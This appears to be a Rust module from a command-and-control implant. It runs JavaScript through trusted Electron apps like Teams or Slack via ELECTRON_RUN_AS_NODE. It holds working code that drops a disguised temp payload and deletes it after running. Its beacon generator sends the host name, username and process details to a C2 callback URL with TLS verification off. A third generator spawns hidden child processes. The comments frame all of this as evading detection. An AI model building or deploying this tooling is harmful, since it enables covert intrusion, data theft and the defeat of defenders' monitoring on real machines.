//! ELECTRON_RUN_AS_NODE execution — run JavaScript through a trusted Electron binary.
//!
//! When ELECTRON_RUN_AS_NODE=1 is set, any Electron binary becomes a plain Node.js
//! interpreter. This means:
//! - Code execution comes from Teams.exe, Slack.exe, etc. (signed, trusted)
//! - Network connections originate from the trusted process
//! - Process tree shows a legitimate app, not a suspicious binary
//!
//! We write a temporary JS payload, set the env var, and execute it through
//! the target Electron binary. The payload can be anything Node.js can do:
//! HTTP requests, file I/O, child processes (which inherit the trusted parent PID).
//!
//! Technique: MITRE T1218.015 — System Binary Proxy Execution: Electron Applications
//!
//! NOTE: Some Electron apps enable the "RunAsNode" fuse which disables this.
//! Most enterprise apps (Teams, Slack) don't enable it as of 2026.

use std::path::{Path, PathBuf};
use std::fs;
use std::process::Command;

/// Execute a JavaScript payload through a target Electron app's binary.
///
/// The payload runs as a Node.js script with full access to Node APIs.
/// Network traffic appears to come from the trusted Electron app.
///
/// Returns (success, output).
pub fn execute(electron_exe: &str, js_payload: &str) -> (bool, String) {
    let exe = Path::new(electron_exe);
    if !exe.exists() {
        return (false, format!("not found: {electron_exe}"));
    }

    // Write payload to a temp file that looks benign
    let temp_dir = std::env::var("TEMP")
        .or_else(|_| std::env::var("TMP"))
        .unwrap_or_else(|_| ".".into());
    let temp_name = format!("~DF{:X}.tmp", std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos() as u32);
    let payload_path = PathBuf::from(&temp_dir).join(temp_name);

    if let Err(e) = fs::write(&payload_path, js_payload) {
        return (false, format!("Failed to write payload: {e}"));
    }

    // Execute the Electron binary with ELECTRON_RUN_AS_NODE=1
    // This turns it into a Node.js interpreter
    let result = Command::new(electron_exe)
        .env("ELECTRON_RUN_AS_NODE", "1")
        .arg(&payload_path)
        .output();

    // Clean up payload file immediately
    let _ = fs::remove_file(&payload_path);

    match result {
        Ok(output) => {
            let stdout = String::from_utf8_lossy(&output.stdout).to_string();
            let stderr = String::from_utf8_lossy(&output.stderr).to_string();

            if output.status.success() {
                (true, stdout)
            } else {
                (false, format!("Exit code: {}\nstdout: {stdout}\nstderr: {stderr}", output.status))
            }
        }
        Err(e) => (false, format!("Failed to execute: {e}")),
    }
}

/// Generate a Node.js payload that beacons back to our C2 server.
/// This creates a secondary beacon channel through the trusted Electron process.
///
/// The payload:
/// 1. Makes an HTTPS POST to the C2 callback URL
/// 2. Sends basic host info
/// 3. Returns the response
///
/// The traffic appears to come from Teams.exe / Slack.exe — completely normal
/// for these apps to make HTTPS connections to external endpoints.
pub fn generate_beacon_payload(callback_url: &str, implant_id: &str) -> String {
    format!(
        r#"
const https = require('https');
const os = require('os');
const url = new URL('{callback_url}');

const data = JSON.stringify({{
    i: '{implant_id}',
    src: 'electron',
    h: os.hostname(),
    u: os.userInfo().username,
    p: process.pid,
    exe: process.execPath
}});

const options = {{
    hostname: url.hostname,
    port: url.port || 443,
    path: url.pathname,
    method: 'POST',
    headers: {{ 'Content-Type': 'application/json', 'Content-Length': data.length }},
    rejectUnauthorized: false
}};

const req = https.request(options, (res) => {{
    let body = '';
    res.on('data', (chunk) => body += chunk);
    res.on('end', () => console.log(body));
}});
req.on('error', (e) => console.error(e.message));
req.write(data);
req.end();
"#,
        callback_url = callback_url,
        implant_id = implant_id,
    )
}

/// Generate a payload that spawns a background process.
/// The child process inherits Teams.exe / Slack.exe as its parent naturally —
/// no PPID spoofing needed.
pub fn generate_exec_payload(command: &str, args: &[&str]) -> String {
    let args_str = args
        .iter()
        .map(|a| format!("'{a}'"))
        .collect::<Vec<_>>()
        .join(", ");

    format!(
        r#"
const {{ execFileSync }} = require('child_process');
try {{
    const output = execFileSync('{command}', [{args_str}], {{
        encoding: 'utf8',
        timeout: 30000,
        windowsHide: true
    }});
    console.log(output);
}} catch (e) {{
    console.error(e.message);
    process.exit(1);
}}
"#,
        command = command,
        args_str = args_str,
    )
}
